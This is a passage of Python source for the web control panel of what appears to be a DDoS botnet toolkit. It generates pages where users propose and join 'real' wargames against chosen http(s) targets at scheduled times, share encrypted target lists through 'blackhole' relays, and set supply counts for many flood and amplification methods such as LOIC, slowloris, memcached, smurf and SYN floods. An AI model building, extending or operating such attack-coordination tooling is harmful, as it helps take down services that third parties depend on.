            your_ranking = "<font color='white'>Rookie [*]</font>"
        elif self.ranking == "Mercenary": # Mercenary
            your_ranking = "<font color='cyan'>Mercenary [**]</font>"
        elif self.ranking == "Bandit": # Bandit 
            your_ranking = "<font color='blueviolet'>Bandit [***]</font>"
        elif self.ranking == "UFOmmander!": # UFOmmander!
            your_ranking = "<font color='blue'>UFOmmander! [****]</font>"
        elif self.ranking == "UFOl33t!": # UFOl33t!
            your_ranking = "<font color='red'>UFOl33t! [&#x25BC;]</font>"
        else:
            your_ranking = "<font color='yellow' size='4'>[-]</font> ( no0b! )" # no0b hacking attempt! ;-)
        if '"grid_token": "NONE"' in open(self.mothership_gridcfg_file).read():
            device_state = "OFF"
            device = "GRID device: <font color='red'>OFF</font><br>"
        else:
            device_state = "ON"
            gridcfg_json_file = open(self.mothership_gridcfg_file, "r") # extract mothership gridcfg
            data = json.load(gridcfg_json_file)
            gridcfg_json_file.close()
            grid_token = data["grid_token"]
            grid_contact = data["grid_contact"]
            grid_contact.encode('utf-8')
            grid_nick = data["grid_nick"]
            grid_nick.encode('utf-8')
            device = "<table cellpadding='5'><tr><td> -CONTACT: "+str(grid_contact)+"</td></tr><tr><td> -NICKNAME: "+str(grid_nick)+"</td></tr><tr><td> -RANKING: "+str(your_ranking)+"</td></tr><tr><td> -ID: "+str(grid_token)+"</td></tr></table>"
        if device_state == "OFF":
            grid_panel = ""
        else:
            grid_table = self.generate_grid()
            grid_panel = grid_table + "<br><div id='cmdOut'></div><br></center><center>"
        if device_state == "OFF":
            dec_panel = ""
        else:
            dec_panel = "<table cellpading='5' cellspacing='10'><tr><td><form method='GET'>Your key: <input type='text' name='grid_key' id='grid_key' size='20' value='"+ str(self.crypto_key) +"'></td><td><a style='color:red;text-decoration:underline red;' onclick=javascript:Decrypt_grid();>Try decryption!</a></form></td></tr></table>"
        if device_state == "OFF":
            sync_panel = ""
        else:
            sync_panel = "<table cellpadding='2' cellspacing='2'><tr><td><table cellpadding='5' cellspacing='5'><tr><td>Blackhole/IP:</td><td><input type='text' name='grid_source' id='grid_source' size='20' value='"+default_blackhole+"'></td></tr></table></td><td><button title='Search for records on that blackhole...' onclick='SyncGrid()' style='color:yellow; height:40px; width:200px; font-weight:bold; background-color:red; border: 2px solid yellow;'>Sync device...</button></td></tr></table><hr>"
        if device_state == "OFF":
            transfer_panel = ""
        else:
            transfer_panel = "<form method='GET'><table cellpadding='5' cellspacing='5'><tr><td><table cellpadding='5' cellspacing='5'><tr><td>Blackhole/IP:</td><td><input type='text' name='grid_source_upload' id='grid_source_upload' size='20' value='"+default_blackhole+"'></td></tr><tr><td>Key (encryption):</td><td><input type='text' name='grid_key_upload' id='grid_key_upload' size='20' value='"+ str(self.crypto_key) +"'></td></tr></table></td><td><button title='Upload stats of your mothership to the Grid of that blackhole...' onclick='TransferGrid()' style='color:yellow; height:40px; width:200px; font-weight:bold; background-color:red; border: 2px solid yellow;'>Transfer data...</button></td></tr></table></form><hr>"
        if device_state == "OFF":
            remove_grid = ""
        else:
            remove_grid = '| <button title="Review your mothership stats..." onclick="Stats()">STATS!</button> | <button title="Syncronize data from a blackhole/grid with your device..." onclick="Sync_panel()">DOWNLOAD!</button> | <button title="Decrypt data with a specific key..." onclick="Decryption_panel()">DECRYPT!</button> | <button title="Send your data to a global blackhole/grid..." onclick="Transfer_panel()">UPLOAD!</button> | <button title="Remove your profile and turn OFF this device..." onclick="RemoveGrid()">TURN OFF!</button>'
        return self.pages["/header"] + """<script language="javascript"> 
function GridProfile() {
        var win_grid_profile = window.open("grid_profile","_parent","fullscreen=no, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function RemoveGrid() {
        var win_grid_profile = window.open("grid_remove","_parent","fullscreen=no, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Stats() {
        var win_grid_profile = window.open("stats","_parent","fullscreen=no, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Sync_panel(){
         document.getElementById("sync_panel_block").style.display = "block";
         document.getElementById("dec_panel").style.display = "none";
         document.getElementById("transfer_panel").style.display = "none";
       }
function SyncGrid(){
        grid_source=document.getElementById("grid_source").value
        if(grid_source == "") {
          window.alert("You need to enter a valid IP (with a 'blackhole' listening on).");
          return
         }else{
          params="grid_source="+escape(grid_source)
         runCommandX("cmd_sync_grid",params)
         setTimeout("location.reload()", 10000)
         }
      }
function Transfer_panel(){
         document.getElementById("transfer_panel").style.display = "block";
         document.getElementById("sync_panel_block").style.display = "none";
         document.getElementById("dec_panel").style.display = "none";
       }
function TransferGrid() {
        grid_source=document.getElementById("grid_source_upload").value
        grid_key=document.getElementById("grid_key_upload").value
        if(grid_source == "") {
          window.alert("You need to enter a valid IP (with a 'blackhole' listening on).");
          return
        }else{
          if(grid_key == "") {
            window.alert("You need to enter a valid key (provided by someone)");
            return
          }else{
            params="grid_source="+escape(grid_source)+"&grid_key="+escape(grid_key)
            runCommandX("cmd_transfer_grid",params)
            setTimeout("location.reload()", 10000)
          }
        }
       }
function Decryption_panel(){
         document.getElementById("dec_panel").style.display = "block";
         document.getElementById("transfer_panel").style.display = "none";
         document.getElementById("sync_panel_block").style.display = "none";
       }
function Decrypt_grid(){
        grid_key=document.getElementById("grid_key").value
        if(grid_key == "") {
          window.alert("You need to enter a valid key (provided by someone)");
          return
         }else{
          params="grid_key="+escape(grid_key)
         runCommandX("cmd_decrypt_grid",params)
         panel_enc = document.getElementById("grid_panel_enc").style.display
         if(panel_enc == "block"){
         panel_enc = document.getElementById("grid_panel_enc").style.display = 'none';
         }
        }
      }
function GridFilter(filter, key){
        params="filter="+escape(filter)+"&key="+escape(key)
        runCommandX("cmd_grid_filter", params)
        setTimeout("Decrypt_grid()", 2000)
     }
</script>
</head><body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<br><center>
<table cellpadding="5" cellspacing="5"><tr>
<td><a href="javascript:alert('7337-VH13 says: """ + self.ranking + """... Welcome to the Crypto-Grid!. A good place to represent our Federation.');"><img src='data:image/png;base64,"""+self.alien6_img+"""'></a></td><td>
<table cellpading="5" cellspacing="10"><tr><td>"""+device+"""<br><button title="Set your profile for this device..." onclick="GridProfile()">CONFIGURE!</button> """+remove_grid+"""</td></tr></table></tr></table>
<hr><div id='sync_panel_block' name='sync_panel_block' style='display:none;'>"""+sync_panel+"""</div><div id='transfer_panel' name='transfer_panel' style='display:none;'>"""+transfer_panel+"""</div><div id="dec_panel" style="display:none;">"""+dec_panel+"""<hr></div>"""+grid_panel+"""
""" + self.pages["/footer"]

    def generate_wargames(self):
        with open(self.wargames_file) as f:
            for line in f:
                line = line.strip()
            f.close()
            wargames_table = "<table cellpadding='5' cellspacing='5' border='1'><tr><td align='center'><u>CREATION:</u></td><td align='center'><u>TARGET:</u></td><td align='center'><u>DATE:</u></td><td align='center'><u>ETA:</u></td><td align='center'><u>STATUS:</u></td></tr>"
            for m in self.list_wargames: # list = creation, target, estimated
                if wargames_msg_sep in m:
                    m = m.split(wargames_msg_sep)
                    wargame_creation = m[0][0:12] # creation date
                    wargame_creation = ''.join(random.sample(wargame_creation,len(wargame_creation))) # creation date (obfuscation)
                    wargame_target = m[1][0:12] # target (obfuscation)
                    wargame_target = ''.join(random.sample(wargame_target,len(wargame_target))) # target (obfuscation)
                    wargame_estimated = m[2][0:12] # estimated date
                    wargame_estimated = ''.join(random.sample(wargame_estimated,len(wargame_estimated))) # estimated date (obfuscation)
                    wargame_state = str("HSvtfBFwQBSms8h/7Ra/tKGNYp7KqiiNeOMPzDmrChJqyBJ+yuRiHpY9H+/LDQ==")[0:12] # state ("ENCRYPTED!")
                    wargame_state = ''.join(random.sample(wargame_state,len(wargame_state))) # state (obfuscation)
                    wargame_status = wargame_state # status (obfuscated like state)
                    wargames_table += "<tr><td align='center'>"+str(wargame_creation)+"</td><td align='center'>"+str(wargame_target)+"</td><td align='center'>"+str(wargame_estimated)+"</td><td align='center'>"+str(wargame_state)+"</td><td align='center'>"+str(wargame_status)+"</td></tr>"
            wargames_table += "</table>"
            mother_wargame = "<div id='wargames_panel_enc' style='display:block'>"
            wargames_table = mother_wargame + wargames_table + "</div>"
            return wargames_table

    def html_wargames(self):
        l = time.ctime(os.path.getmtime(self.wargames_file)) # get last modified time
        now = strftime("%d-%m-%Y %H:%M:%S", gmtime())
        wargames_table = self.generate_wargames()
        return self.pages["/header"] + """<script language="javascript">
function Decrypt_wargames(){
        wargames_deckey=document.getElementById("wargames_deckey").value
        if(wargames_deckey == "") {
          window.alert("You need to enter a valid key (provided by someone)");
          return
         }else{
          params="wargames_deckey="+escape(wargames_deckey)
         runCommandX("cmd_decrypt_wargames",params)
         panel_enc = document.getElementById("wargames_panel_enc").style.display
         if(panel_enc == "block"){
           panel_enc = document.getElementById("wargames_panel_enc").style.display = 'none';
        }
       }
      }
function SyncWargames(){
        wargames_source=document.getElementById("wargames_source").value
        if(wargames_source == "") {
          window.alert("You need to enter a valid IP (with a 'blackhole' listening on).");
          return
         }else{
          params="wargames_source="+escape(wargames_source)
         runCommandX("cmd_sync_wargames",params)
         setTimeout("location.reload()", 10000)
         }
      }
function Send() {
        wargames_source2=document.getElementById("wargames_source2").value
        wargames_enckey=document.getElementById("wargames_enckey").value
        wargames_target=document.getElementById("wargames_target").value
        wargames_estimated=document.getElementById("wargames_estimated").value
        if(wargames_source2 == "") {
          window.alert("You need to enter a valid IP (with a 'blackhole' listening on).");
          return
        }else{
          if(wargames_enckey == "") {
            window.alert("You need to enter a valid key (provided by someone)");
            return
          }else{
            params="wargames_source2="+escape(wargames_source2)+"&wargames_enckey="+escape(wargames_enckey)+"&wargames_target="+escape(wargames_target)+"&wargames_estimated="+escape(wargames_estimated)
            runCommandX("cmd_transfer_wargame",params)
            setTimeout("location.reload()", 10000)
          }
        }
      }
function JobRemove(id) {
        params="id="+escape(id)
        runCommandX("cmd_job_remove",params)
        setTimeout("Decrypt_wargames()", 2000)
      }
function JobAdd(id) {
        params="id="+escape(id)
        runCommandX("cmd_job_add", params)
        setTimeout("Decrypt_wargames()", 2000)
     }
function JobAddAll() {
        runCommandX("cmd_job_add_all")
        setTimeout("Decrypt_wargames()", 2000)
     }
function JobCancel(id) {
        params="id="+escape(id)
        runCommandX("cmd_job_cancel", params)
        setTimeout("Decrypt_wargames()", 2000)
     }
function JobRemoveAll(key) {
        params="key="+escape(key)
        runCommandX("cmd_job_remove_all", params)
        setTimeout("Decrypt_wargames()", 2000)
     }
function JobCancelAll() {
        runCommandX("cmd_job_cancel_all")
        setTimeout("Decrypt_wargames()", 2000)
     }
function JobFilter(filter, key) {
        params="filter="+escape(filter)+"&key="+escape(key)
        runCommandX("cmd_job_filter", params)
        setTimeout("Decrypt_wargames()", 2000)
}
function EditSupply(){
        if(document.getElementById("supply_edit").value == "EDIT"){
          document.getElementById("supply_botnet").readOnly = false;
          document.getElementById("supply_loic").readOnly = false;
          document.getElementById("supply_loris").readOnly = false;
          document.getElementById("supply_memcached").readOnly = false;
          document.getElementById("supply_chargen").readOnly = false;
          document.getElementById("supply_cldap").readOnly = false;
          document.getElementById("supply_ssdp").readOnly = false;
          document.getElementById("supply_qotd").readOnly = false;
          document.getElementById("supply_tftp").readOnly = false;
          document.getElementById("supply_wsdisco").readOnly = false;
          document.getElementById("supply_coap").readOnly = false;
          document.getElementById("supply_mssql").readOnly = false;
          document.getElementById("supply_arms").readOnly = false;
          document.getElementById("supply_plex").readOnly = false;
          document.getElementById("supply_netbios").readOnly = false;
          document.getElementById("supply_ripv1").readOnly = false;
          document.getElementById("supply_middlebox").readOnly = false;
          document.getElementById("supply_rapidreset").readOnly = false;
          document.getElementById("supply_slowread").readOnly = false;
          document.getElementById("supply_goldeneye").readOnly = false;
          document.getElementById("supply_finflood").readOnly = false;
          document.getElementById("supply_ufosyn").readOnly = false;
          document.getElementById("supply_spray").readOnly = false;
          document.getElementById("supply_smurf").readOnly = false;
          document.getElementById("supply_xmas").readOnly = false;
          document.getElementById("supply_nuke").readOnly = false;
          document.getElementById("supply_tachyon").readOnly = false;
          document.getElementById("supply_monlist").readOnly = false;
          document.getElementById("supply_fraggle").readOnly = false;
          document.getElementById("supply_sniper").readOnly = false;
          document.getElementById("supply_ufoack").readOnly = false;
          document.getElementById("supply_uforst").readOnly = false;
          document.getElementById("supply_droper").readOnly = false;
          document.getElementById("supply_overlap").readOnly = false;
          document.getElementById("supply_pinger").readOnly = false;
          document.getElementById("supply_ufoudp").readOnly = false;
          document.getElementById("supply_edit").title = "Set global army supply..."
          document.getElementById("supply_edit").value = "SET"
          document.getElementById("supply_edit").innerHTML = "SET!"
        }else{
          supply_botnet=document.getElementById("supply_botnet").value
          supply_loic=document.getElementById("supply_loic").value
          supply_loris=document.getElementById("supply_loris").value
          supply_memcached=document.getElementById("supply_memcached").value
          supply_chargen=document.getElementById("supply_chargen").value
          supply_cldap=document.getElementById("supply_cldap").value
          supply_ssdp=document.getElementById("supply_ssdp").value
          supply_qotd=document.getElementById("supply_qotd").value
          supply_tftp=document.getElementById("supply_tftp").value
          supply_wsdisco=document.getElementById("supply_wsdisco").value
          supply_coap=document.getElementById("supply_coap").value
          supply_mssql=document.getElementById("supply_mssql").value
          supply_arms=document.getElementById("supply_arms").value
          supply_plex=document.getElementById("supply_plex").value
          supply_netbios=document.getElementById("supply_netbios").value
          supply_ripv1=document.getElementById("supply_ripv1").value
          supply_middlebox=document.getElementById("supply_middlebox").value
          supply_rapidreset=document.getElementById("supply_rapidreset").value
          supply_slowread=document.getElementById("supply_slowread").value
          supply_goldeneye=document.getElementById("supply_goldeneye").value
          supply_finflood=document.getElementById("supply_finflood").value
          supply_ufosyn=document.getElementById("supply_ufosyn").value
          supply_spray=document.getElementById("supply_spray").value
          supply_smurf=document.getElementById("supply_smurf").value
          supply_xmas=document.getElementById("supply_xmas").value
          supply_nuke=document.getElementById("supply_nuke").value
          supply_tachyon=document.getElementById("supply_tachyon").value
          supply_monlist=document.getElementById("supply_monlist").value
          supply_fraggle=document.getElementById("supply_fraggle").value
          supply_sniper=document.getElementById("supply_sniper").value
          supply_ufoack=document.getElementById("supply_ufoack").value
          supply_uforst=document.getElementById("supply_uforst").value
          supply_droper=document.getElementById("supply_droper").value
          supply_overlap=document.getElementById("supply_overlap").value
          supply_pinger=document.getElementById("supply_pinger").value
          supply_ufoudp=document.getElementById("supply_ufoudp").value
          if(isNaN(parseFloat(supply_botnet)) || parseFloat(supply_botnet) < 0) {
            window.alert("You need to enter a valid BOTNET supply number (int>=0)");
            return
          }else{
            if(isNaN(parseFloat(supply_loic)) || parseFloat(supply_loic) < 0) {
              window.alert("You need to enter a valid LOIC supply number (int>=0)");
              return
            }else{
                if(isNaN(parseFloat(supply_loris)) || parseFloat(supply_loris) < 0) {
                window.alert("You need to enter a valid LORIS supply number (int>=0)");
                return
              }else{
                  if(isNaN(parseFloat(supply_ufosyn)) || parseFloat(supply_ufosyn) < 0) {
                  window.alert("You need to enter a valid UFOSYN supply number (int>=0)");
                  return
       		 }else{
                     if(isNaN(parseFloat(supply_spray)) || parseFloat(supply_spray) < 0) {
                     window.alert("You need to enter a valid SPRAY supply number (int>=0)");
                     return
                   }else{
                      if(isNaN(parseFloat(supply_smurf)) || parseFloat(supply_smurf) < 0) {
                      window.alert("You need to enter a valid SMURF supply number (int>=0)");
                      return
                     }else{
                       if(isNaN(parseFloat(supply_xmas)) || parseFloat(supply_xmas) < 0) {
                       window.alert("You need to enter a valid XMAS supply number (int>=0)");
                       return
                      }else{
                       if(isNaN(parseFloat(supply_nuke)) || parseFloat(supply_nuke) < 0) {
                       window.alert("You need to enter a valid NUKE supply number (int>=0)");
                       return
                       }else{
                        if(isNaN(parseFloat(supply_tachyon)) || parseFloat(supply_tachyon) < 0) {
                        window.alert("You need to enter a valid TACHYON supply number (int>=0)");
                        return
                        }else{
                         if(isNaN(parseFloat(supply_monlist)) || parseFloat(supply_monlist) < 0) {
                         window.alert("You need to enter a valid MONLIST supply number (int>=0)");
                         return
                         }else{
                          if(isNaN(parseFloat(supply_fraggle)) || parseFloat(supply_fraggle) < 0) {
                          window.alert("You need to enter a valid FRAGGLE supply number (int>=0)");
                          return
                          }else{
                           if(isNaN(parseFloat(supply_sniper)) || parseFloat(supply_sniper) < 0) {
                           window.alert("You need to enter a valid SNIPER supply number (int>=0)");
                           return
                          }else{
                           if(isNaN(parseFloat(supply_ufoack)) || parseFloat(supply_ufoack) < 0) {
                           window.alert("You need to enter a valid UFOACK supply number (int>=0)");
                           return
                          }else{
                           if(isNaN(parseFloat(supply_uforst)) || parseFloat(supply_uforst) < 0) {
                           window.alert("You need to enter a valid UFORST supply number (int>=0)");
                           return
                           }else{
                            if(isNaN(parseFloat(supply_droper)) || parseFloat(supply_droper) < 0) {
                            window.alert("You need to enter a valid DROPER supply number (int>=0)");
                            return
                           }else{
                            if(isNaN(parseFloat(supply_overlap)) || parseFloat(supply_overlap) < 0) {
                            window.alert("You need to enter a valid OVERLAP supply number (int>=0)");
                            return
                          }else{
                           if(isNaN(parseFloat(supply_pinger)) || parseFloat(supply_pinger) < 0) {
                           window.alert("You need to enter a valid PINGER supply number (int>=0)");
                           return
                          }else{
                            if(isNaN(parseFloat(supply_ufoudp)) || parseFloat(supply_ufoudp) < 0) {
                            window.alert("You need to enter a valid UFOUDP supply number (int>=0)");
                            return
                    }else{
	                document.getElementById("supply_botnet").readOnly = true;
          	        document.getElementById("supply_loic").readOnly = true;
	                document.getElementById("supply_loris").readOnly = true;
	                document.getElementById("supply_memcached").readOnly = true;
	                document.getElementById("supply_chargen").readOnly = true;
	                document.getElementById("supply_cldap").readOnly = true;
	                document.getElementById("supply_ssdp").readOnly = true;
	                document.getElementById("supply_qotd").readOnly = true;
	                document.getElementById("supply_tftp").readOnly = true;
	                document.getElementById("supply_wsdisco").readOnly = true;
	                document.getElementById("supply_coap").readOnly = true;
	                document.getElementById("supply_mssql").readOnly = true;
	                document.getElementById("supply_arms").readOnly = true;
	                document.getElementById("supply_plex").readOnly = true;
	                document.getElementById("supply_netbios").readOnly = true;
	                document.getElementById("supply_ripv1").readOnly = true;
	                document.getElementById("supply_middlebox").readOnly = true;
	                document.getElementById("supply_rapidreset").readOnly = true;
	                document.getElementById("supply_slowread").readOnly = true;
	                document.getElementById("supply_goldeneye").readOnly = true;
	                document.getElementById("supply_finflood").readOnly = true;
	                document.getElementById("supply_ufosyn").readOnly = true;
                        document.getElementById("supply_spray").readOnly = true;
                        document.getElementById("supply_smurf").readOnly = true;
                        document.getElementById("supply_xmas").readOnly = true;
                        document.getElementById("supply_nuke").readOnly = true;
                        document.getElementById("supply_tachyon").readOnly = true;
                        document.getElementById("supply_monlist").readOnly = true;
                        document.getElementById("supply_fraggle").readOnly = true;
                        document.getElementById("supply_sniper").readOnly = true;
                        document.getElementById("supply_ufoack").readOnly = true;
                        document.getElementById("supply_uforst").readOnly = true;
                        document.getElementById("supply_droper").readOnly = true;
                        document.getElementById("supply_overlap").readOnly = true;
                        document.getElementById("supply_pinger").readOnly = true;
                        document.getElementById("supply_ufoudp").readOnly = true;
	                document.getElementById("supply_edit").title = "Edit global army supply..."
	                document.getElementById("supply_edit").value = "EDIT"
	                document.getElementById("supply_edit").innerHTML = "EDIT"
                    params="botnet="+escape(supply_botnet)+"&loic="+escape(supply_loic)+"&loris="+escape(supply_loris)+"&ufosyn="+escape(supply_ufosyn)+"&spray="+escape(supply_spray)+"&smurf="+escape(supply_smurf)+"&xmas="+escape(supply_xmas)+"&nuke="+escape(supply_nuke)+"&tachyon="+escape(supply_tachyon)+"&monlist="+escape(supply_monlist)+"&fraggle="+escape(supply_fraggle)+"&sniper="+escape(supply_sniper)+"&ufoack="+escape(supply_ufoack)+"&uforst="+escape(supply_uforst)+"&droper="+escape(supply_droper)+"&overlap="+escape(supply_overlap)+"&pinger="+escape(supply_pinger)+"&ufoudp="+escape(supply_ufoudp)+"&memcached="+escape(supply_memcached)+"&chargen="+escape(supply_chargen)+"&cldap="+escape(supply_cldap)+"&ssdp="+escape(supply_ssdp)+"&qotd="+escape(supply_qotd)+"&tftp="+escape(supply_tftp)+"&wsdisco="+escape(supply_wsdisco)+"&coap="+escape(supply_coap)+"&mssql="+escape(supply_mssql)+"&arms="+escape(supply_arms)+"&plex="+escape(supply_plex)+"&netbios="+escape(supply_netbios)+"&ripv1="+escape(supply_ripv1)+"&middlebox="+escape(supply_middlebox)+"&rapidreset="+escape(supply_rapidreset)+"&slowread="+escape(supply_slowread)+"&goldeneye="+escape(supply_goldeneye)+"&finflood="+escape(supply_finflood)
                    runCommandX("cmd_edit_supply",params)
                    setTimeout("Decrypt_wargames()", 2000)
                             }
                            }
                           }
                          }
                         }
                        }
                       }
                      }
                     }
                    }
                  }
                }
              }
            }
         }
       }
     }
   }
 }
}
</script>
</head><body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<br>
<center>
<table cellpadding="5" cellspacing="5"><tr>
<td><a href="javascript:alert('Vnïjwvödvnh says: """ + self.ranking + """... Are you searching for some real action?. Well, this is your place...');"><img src='data:image/png;base64,"""+self.alien8_img+"""'></a></td>
<td>
<pre>This feature will allow you to propose/join some real 'wargames'.

<hr>
<center><table cellpadding="5" border="1"><tr><td>Blackhole/IP:</td><td><input type='text' name='wargames_source' id='wargames_source' size='20' value='"""+default_blackhole+"""'></td><td><button title="Download 'wargames' proposed by other motherships..." onclick="SyncWargames()">DOWNLOAD!</button></td><td><form method='GET'><input type="hidden" name="wargames_deckey" id="wargames_deckey" size="20" value='"""+self.crypto_key+"""' READONLY><a style='color:red;text-decoration:underline red;' onclick=javascript:Decrypt_wargames();>Try decryption!</a></td></tr></table></center></form><br><hr><form method='GET'><table cellpadding='5' cellspacing='5'><tr><td>Your proposal:</td><td><input type="text" name="wargames_target" id="wargames_target" size="30" placeholder="http(s)://" required pattern="https?://.+"></td></tr><tr><td>Date time (UTC):</td><td><input type="text" name="wargames_estimated" id="wargames_estimated" size="20" placeholder="dd-mm-yyyy hh:mm:ss" required pattern=".+-.+-.+ .+:.+:.+"> (ex: """+str(now)+""")</td></tr><tr><td>Blackhole/IP:</td><td><input type='text' name='wargames_source2' id='wargames_source2' size='20' value='"""+default_blackhole+"""'></td></tr><tr><td><input type="hidden" name="wargames_enckey" id="wargames_enckey" size="20" value='"""+self.crypto_key+"""' READONLY></td></tr></table></form><button title="Send your proposal to other motherships..." onClick=Send() style="color:yellow; height:40px; width:240px; font-weight:bold; background-color:red; border: 2px solid yellow;">SEND!</button></pre></td></tr></table>
<hr><br>
<u>WARGAMES</u>: (Last Update: <font color='green'>"""+str(l)+"""</font>)<br><br>"""+wargames_table+"""<div id='cmdOut'></div><br><br>"""+ self.pages["/footer"]

    def generate_links(self):
        with open(self.links_file) as f:
            for line in f:
                line = line.strip()
            f.close()
            links_table = "<table cellpadding='5' cellspacing='5' border='1'><tr><td align='center'><u>CREATION:</u></td><td align='center'><u>TOPIC:</u></td><td align='center'><u>URL:</u></td></tr>"
            for m in self.list_links: # list = creation, topic, url
                if links_msg_sep in m:
                    m = m.split(links_msg_sep)
                    link_creation = m[0][0:12] # creation date
                    link_creation = ''.join(random.sample(link_creation,len(link_creation))) # creation date (obfuscation)
                    link_topic = m[1][0:12] # topic
                    link_topic = ''.join(random.sample(link_topic,len(link_topic))) # topic (obfuscation)
                    link_url = m[2][0:12] # url
                    link_url = ''.join(random.sample(link_url,len(link_url))) # link url (obfuscation)
                    links_table += "<tr><td align='center'>"+str(link_creation)+"</td><td align='center'>"+str(link_topic)+"</td><td align='center'>"+str(link_url)+"</td></tr>"
            links_table += "</table>"
            mother_link = "<div id='links_panel_enc' style='display:block'>"
            links_table = mother_link + links_table + "</div>"
            return links_table

    def generate_streams(self):
        with open(self.streams_file) as f:
            for line in f:
                line = line.strip()
            f.close()
            streams_table = "<table cellpadding='5' cellspacing='5' border='1'><tr><td align='center'><u>CREATION:</u></td><td align='center'><u>TOPIC:</u></td><td align='center'><u>STREAM:</u></td></tr>"
            for m in self.list_streams: # list = creation, topic, stream
                if streams_msg_sep in m:
                    m = m.split(streams_msg_sep)
                    stream_creation = m[0][0:12] # creation date
                    strean_creation = ''.join(random.sample(stream_creation,len(stream_creation))) # creation date (obfuscation)
                    stream_topic = m[1][0:12] # topic
                    stream_topic = ''.join(random.sample(stream_topic,len(stream_topic))) # topic (obfuscation)
                    stream_url = m[2][0:12] # url
                    stream_url = ''.join(random.sample(stream_url,len(stream_url))) # stream url (obfuscation)
                    streams_table += "<tr><td align='center'>"+str(stream_creation)+"</td><td align='center'>"+str(stream_topic)+"</td><td align='center'>"+str(stream_url)+"</td></tr>"
            streams_table += "</table>"
            mother_stream = "<div id='streams_panel_enc' style='display:block'>"
            streams_table = mother_stream + streams_table + "</div>"
            return streams_table

    def generate_games(self):
        games_table = "<table cellpadding='5' cellspacing='5' border='1'><tr><td align='center'><u>NAME:</u></td><td align='center'><u>DESCRIPTION:</u></td><td><u>ACTION:</u></td></tr>"
        with open(self.games_file) as f:
            for line in f:
                line = line.strip()
                if games_msg_sep in line:
                    line = line.split(games_msg_sep)
                    game_name = line[0] # name
                    game_description = line[1] # description
                    games_table += "<tr><td align='center'><a onClick='javascript:PlayGame()'>"+str(game_name)+"</a></td><td align='center'>"+str(game_description)+"</td><td align='center'><button id='play_game' onclick='PlayGame();return false;'>PLAY!</button></td></tr>"
            games_table += "</table>"
            f.close()
        mother_games = "<div id='games_panel_enc' style='display:block'>"
        games_table = mother_games + games_table + "</div>"
        return games_table

    def generate_browser(self):
        browser_table = "<iframe width='90%' height='600px' src='"+browser_init_page+"'></frame>"
        return browser_table

    def generate_globalnet(self):
        with open(self.globalnet_file) as f:
            for line in f:
                line = line.strip()
            f.close()
            globalnet_table = "<table cellpadding='5' cellspacing='5' border='1'><tr><td align='center'><u>OWNER:</u></td><td align='center'><u>COMMENT:</u></td><td align='center'><u>WARPING:</u></td></tr>"
            for m in self.list_globalnet: # list = owner, comment, warping, ip
                if globalnet_msg_sep in m:
                    m = m.split(globalnet_msg_sep)
                    globalnet_owner = m[0][0:12] # owner
                    globalnet_owner = ''.join(random.sample(globalnet_owner,len(globalnet_owner))) # owner (obfuscation)
                    globalnet_comment = m[1][0:32] # comment
                    globalnet_comment = ''.join(random.sample(globalnet_comment,len(globalnet_comment))) # globalnet (obfuscation)
                    globalnet_warp = m[2][0:12] # warp
                    globalnet_warp = ''.join(random.sample(globalnet_warp,len(globalnet_warp))) # warp (obfuscation)
                    globalnet_table += "<tr><td align='center'>"+str(globalnet_owner)+"</td><td align='center'>"+str(globalnet_comment)+"</td><td align='center'>"+str(globalnet_warp)+"</td></tr>"
            globalnet_table += "</table>"
            mother_globalnet = "<div id='globalnet_panel_enc' style='display:block'>"
            globalnet_table = mother_globalnet + globalnet_table + "</div>"
            return globalnet_table

    def html_links(self):
        l = time.ctime(os.path.getmtime(self.links_file)) # get last modified time
        now = strftime("%d-%m-%Y %H:%M:%S", gmtime())
        links_table = self.generate_links()
        return self.pages["/header"] + """<script language="javascript">
function Decrypt_links(){
        link_deckey=document.getElementById("link_deckey").value
        if(link_deckey == "") {
          window.alert("You need to enter a valid key (provided by someone)");
          return
         }else{
          params="link_deckey="+escape(link_deckey)
         runCommandX("cmd_decrypt_links",params)
         panel_enc = document.getElementById("links_panel_enc").style.display
         if(panel_enc == "block"){
           panel_enc = document.getElementById("links_panel_enc").style.display = 'none';
        }
       }
      }
function Ranking() {
        var win_ranking = window.open("ranking","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Grid() {
        var win_grid = window.open("grid","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Board() {
        var win_board = window.open("board","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Stats() {
        var win_stats = window.open("stats","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Streams() {
        var win_streams = window.open("streams","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function SyncLinks(){
        link_source=document.getElementById("link_source").value
        if(link_source == "") {
          window.alert("You need to enter a valid IP (with a 'blackhole' listening on).");
          return
         }else{
          params="link_source="+escape(link_source)
         runCommandX("cmd_sync_links",params)
         setTimeout("location.reload()", 10000)
         }
      }
function LinkFilter(filter, key) {
        params="filter="+escape(filter)+"&key="+escape(key)
        runCommandX("cmd_link_filter", params)
        setTimeout("Decrypt_links()", 2000)
}
function Send() {
        link_source2=document.getElementById("link_source2").value
        link_enckey=document.getElementById("link_enckey").value
        link_topic=document.getElementById("link_topic").value
        link_url=document.getElementById("link_url").value
        if(link_source2 == "") {
          window.alert("You need to enter a valid IP (with a 'blackhole' listening on).");
          return
        }else{
          if(link_enckey == "") {
            window.alert("You need to enter a valid key (provided by someone)");
            return
          }else{
            if(link_url == "http://127.0.0.1") {
            window.alert("You need to enter a valid link");
            return
          }else{
